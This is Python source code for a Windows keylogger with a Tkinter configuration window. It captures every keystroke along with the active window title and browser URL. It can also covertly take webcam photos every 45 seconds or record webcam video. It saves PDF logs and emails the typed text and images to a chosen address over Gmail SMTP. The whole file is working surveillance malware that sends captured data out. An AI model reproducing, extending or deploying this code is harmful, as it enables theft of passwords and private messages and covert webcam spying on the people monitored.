import cv2
import tkinter as tk
from tkinter import ttk, messagebox, filedialog
from pynput import keyboard
from datetime import datetime
import time
import smtplib
import ssl
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders
from reportlab.pdfgen import canvas
import win32gui
import win32com.client
import threading
import os

class KeyloggerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Keylogger Configuration")
        self.root.geometry("550x500")
        self.root.resizable(False, False)

        # Configure styles
        self.style = ttk.Style()
        self.style.configure("TLabel", font=("Arial", 10))
        self.style.configure("TButton", font=("Arial", 10))
        self.style.configure("TRadiobutton", font=("Arial", 10))

        # Frame for inputs
        self.frame = ttk.Frame(root, padding="20")
        self.frame.pack(fill=tk.BOTH, expand=True)

        # Sender Email
        ttk.Label(self.frame, text="Sender Email (Gmail):").grid(row=0, column=0, sticky=tk.W, pady=5)
        self.sender_email = ttk.Entry(self.frame, width=40)
        self.sender_email.grid(row=0, column=1, pady=5)

        # App Password
        ttk.Label(self.frame, text="Gmail App Password(without space):").grid(row=1, column=0, sticky=tk.W, pady=5)
        self.app_password = ttk.Entry(self.frame, show="*", width=40)
        self.app_password.grid(row=1, column=1, pady=5)

        # Receiver Email
        ttk.Label(self.frame, text="Receiver Email:").grid(row=2, column=0, sticky=tk.W, pady=5)
        self.receiver_email = ttk.Entry(self.frame, width=40)
        self.receiver_email.grid(row=2, column=1, pady=5)

        # Time Interval (Logging)
        ttk.Label(self.frame, text="Log Interval (seconds):").grid(row=3, column=0, sticky=tk.W, pady=5)
        self.time_interval = ttk.Entry(self.frame, width=40)
        self.time_interval.insert(0, "300")  # Default: 5 minutes
        self.time_interval.grid(row=3, column=1, pady=5)

        # Capture Mode Selection
        ttk.Label(self.frame, text="Capture Mode:").grid(row=4, column=0, sticky=tk.W, pady=5)
        self.capture_mode = tk.StringVar(value="keylogger_only")  # Default: Keylogger only
        ttk.Radiobutton(self.frame, text="Keylogger Only", variable=self.capture_mode, value="keylogger_only").grid(row=4, column=1, sticky=tk.W)
        ttk.Radiobutton(self.frame, text="Keylogger + Photos (45s)", variable=self.capture_mode, value="photos").grid(row=5, column=1, sticky=tk.W)
        ttk.Radiobutton(self.frame, text="Keylogger + Video", variable=self.capture_mode, value="video").grid(row=6, column=1, sticky=tk.W)

        # Output Directory
        ttk.Label(self.frame, text="Output Directory:").grid(row=7, column=0, sticky=tk.W, pady=5)
        self.output_dir = ttk.Entry(self.frame, width=40)
        self.output_dir.grid(row=7, column=1, pady=5)
        ttk.Button(self.frame, text="Browse", command=self.browse_directory).grid(row=7, column=2, padx=5)

        # Buttons
        self.button_frame = ttk.Frame(self.frame)
        self.button_frame.grid(row=8, column=0, columnspan=3, pady=20)

        self.start_button = ttk.Button(self.button_frame, text="Start Keylogger", command=self.start_keylogger)
        self.start_button.pack(side=tk.LEFT, padx=10)

        self.stop_button = ttk.Button(self.button_frame, text="Stop Keylogger", command=self.stop_keylogger, state=tk.DISABLED)
        self.stop_button.pack(side=tk.LEFT, padx=10)

        # Status Label
        self.status_label = ttk.Label(self.frame, text="Status: Ready", foreground="green")
        self.status_label.grid(row=9, column=0, columnspan=3, pady=10)

        # Keylogger state
        self.listener = None
        self.is_running = False
        self.last_state = None
        self.video_writer = None
        self.photo_interval = 45  # Seconds between photos

    def browse_directory(self):
        directory = filedialog.askdirectory()
        if directory:
            self.output_dir.delete(0, tk.END)
            self.output_dir.insert(0, directory)

    def start_keylogger(self):
        # Validate inputs
        sender = self.sender_email.get()
        password = self.app_password.get()
        receiver = self.receiver_email.get()
        interval = self.time_interval.get()
        output_dir = self.output_dir.get()

        if not all([sender, password, receiver, interval]):
            messagebox.showerror("Error", "All fields are required!")
            return

        try:
            interval = int(interval)
        except ValueError:
            messagebox.showerror("Error", "Time interval must be a number!")
            return

        if not output_dir:
            output_dir = os.getcwd()  # Default to current directory

        # Update UI
        self.start_button.config(state=tk.DISABLED)
        self.stop_button.config(state=tk.NORMAL)
        self.status_label.config(text="Status: Running", foreground="blue")

        # Start keylogger in a background thread
        self.is_running = True
        threading.Thread(
            target=self.run_keylogger,
            args=(sender, password, receiver, interval, output_dir),
            daemon=True
        ).start()

    def stop_keylogger(self):
        self.is_running = False
        if self.listener:
            self.listener.stop()
        if self.video_writer:
            self.video_writer.release()
            self.video_writer = None
        self.start_button.config(state=tk.NORMAL)
        self.stop_button.config(state=tk.DISABLED)
        self.status_label.config(text="Status: Stopped", foreground="red")
        messagebox.showinfo("Info", "Keylogger stopped.")

    def run_keylogger(self, sender_email, app_password, receiver_email, time_interval, output_dir):
        typed_text = ""
        current_window = ""
        current_url = ""
        start_time = None
        last_photo_time = 0

        def send_to_gmail(subject, message, attachment_path=None):
            try:
                msg = MIMEMultipart()
                msg["Subject"] = subject
                msg["From"] = sender_email
                msg["To"] = receiver_email
                msg.attach(MIMEText(message, "plain"))

                if attachment_path:
                    with open(attachment_path, "rb") as attachment:
                        part = MIMEBase("application", "octet-stream")
                        part.set_payload(attachment.read())
                    encoders.encode_base64(part)
                    part.add_header(
                        "Content-Disposition",
                        f"attachment; filename={os.path.basename(attachment_path)}",
                    )
                    msg.attach(part)

                context = ssl.create_default_context()
                with smtplib.SMTP_SSL("smtp.gmail.com", 465, context=context) as server:
                    server.login(sender_email, app_password)
                    server.sendmail(sender_email, receiver_email, msg.as_string())
            except Exception as e:
                print("Email error:", e)

        def get_active_window_title():
            try:
                window = win32gui.GetForegroundWindow()
                return win32gui.GetWindowText(window)
            except:
                return "Unknown Window"


        def get_browser_url():
            try:
                shell = win32com.client.Dispatch("Shell.Application")
                for window in shell.Windows():
                    url = window.LocationURL
                    if url.startswith("http"):
                        return url
            except:
                pass
            return ""

        def take_photo():
            try:
                cam = cv2.VideoCapture(0)
                ret, frame = cam.read()
                if ret:
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    photo_path = os.path.join(output_dir, f"photo_{timestamp}.jpg")
                    cv2.imwrite(photo_path, frame)
                    print(f"📸 Photo saved: {photo_path}")
                    cam.release()
                    return photo_path
                else:
                    print("❌ Failed to capture photo")
                    cam.release()
                    return None
            except Exception as e:
                print("❌ Webcam error:", e)
                return None

        def start_video_recording():
            try:
                cam = cv2.VideoCapture(0)
                frame_width = int(cam.get(3))
                frame_height = int(cam.get(4))
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                video_path = os.path.join(output_dir, f"video_{timestamp}.avi")
                fourcc = cv2.VideoWriter_fourcc(*'XVID')
                self.video_writer = cv2.VideoWriter(video_path, fourcc, 20.0, (frame_width, frame_height))
                print(f"🎥 Started recording: {video_path}")
                return video_path
            except Exception as e:
                print("❌ Video recording error:", e)
                return None

        def analyze_typing(text, start, end):
            words = len(text.strip().split())
            duration = max(end - start, 1)
            wps = round(words / duration, 2)
            return words, duration, wps

        def get_log_filename():
            os.makedirs(os.path.join(output_dir, "logs"), exist_ok=True)
            timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
            return os.path.join(output_dir, "logs", f"log_{timestamp}.pdf")

        def write_to_log(data, file_name):
            c = canvas.Canvas(file_name)
            y = 800
            for line in data.split("\n"):
                c.drawString(50, y, line)
                y -= 20
                if y < 50:
                    c.showPage()
                    y = 800
            c.save()

        def end_session():
            nonlocal typed_text, start_time, current_window, current_url
            if not typed_text.strip() or start_time is None:
                return

            end_time = time.time()
            words, duration, wps = analyze_typing(typed_text, start_time, end_time)

            log_entry = f"""
📅 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
🪟 Window: {current_window}
🌐 URL: {current_url if current_url else 'N/A'}
⌨ Text Typed: {typed_text.strip()}
🔤 Words Typed: {words}
⏱ Duration: {round(duration, 2)} seconds
⚡ Typing Speed: {wps} words/sec
"""
            pdf_filename = get_log_filename()
            write_to_log(log_entry, pdf_filename)
            send_to_gmail("Keylogger Report", log_entry, pdf_filename)
            typed_text = ""
            start_time = None

        def on_press(key):
            nonlocal typed_text, current_window, start_time, current_url, last_photo_time
            new_window = get_active_window_title()

            # Window/URL tracking
            if new_window != current_window:
                end_session()
                current_window = new_window
                current_url = get_browser_url()
                start_time = time.time()

            # Keylogging
            try:
                if hasattr(key, 'char') and key.char is not None:
                    typed_text += key.char
                elif key == keyboard.Key.space:
                    typed_text += " "
                elif key == keyboard.Key.enter:
                    typed_text += "\n"
                elif key == keyboard.Key.backspace:
                    typed_text = typed_text[:-1]
                elif key == keyboard.Key.esc:
                    self.stop_keylogger()
                    return False
            except:
                pass

        # Initialize media capture based on user selection
        if self.capture_mode.get() == "photos":
            print("🔍 Photo capture enabled (every 45s)")
        elif self.capture_mode.get() == "video":
            video_path = start_video_recording()
            if video_path:
                print(f"🎥 Video recording started: {video_path}")

        # Start listener
        self.listener = keyboard.Listener(on_press=on_press)
        self.listener.start()

        # Send startup email
        send_to_gmail("Keylogger Started", "✅ Keylogger started.")

        # Main loop
        while self.is_running:
            current_time = time.time()

            # Photo capture logic
            if self.capture_mode.get() == "photos" and current_time - last_photo_time >= self.photo_interval:
                photo_path = take_photo()
                if photo_path:
                    send_to_gmail("Keylogger Photo", "📸 New photo captured.", photo_path)
                last_photo_time = current_time

            # Video recording logic
            elif self.capture_mode.get() == "video" and self.video_writer:
                ret, frame = cv2.VideoCapture(0).read()
                if ret:
                    self.video_writer.write(frame)

            # Periodic session end
            time.sleep(1)  # Reduce CPU usage
            if current_time - (start_time or current_time) >= time_interval:
                end_session()

        # Cleanup
        if self.video_writer:
            self.video_writer.release()
            self.video_writer = None

        self.listener.stop()

# === Main ===
if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerApp(root)
    root.mainloop()
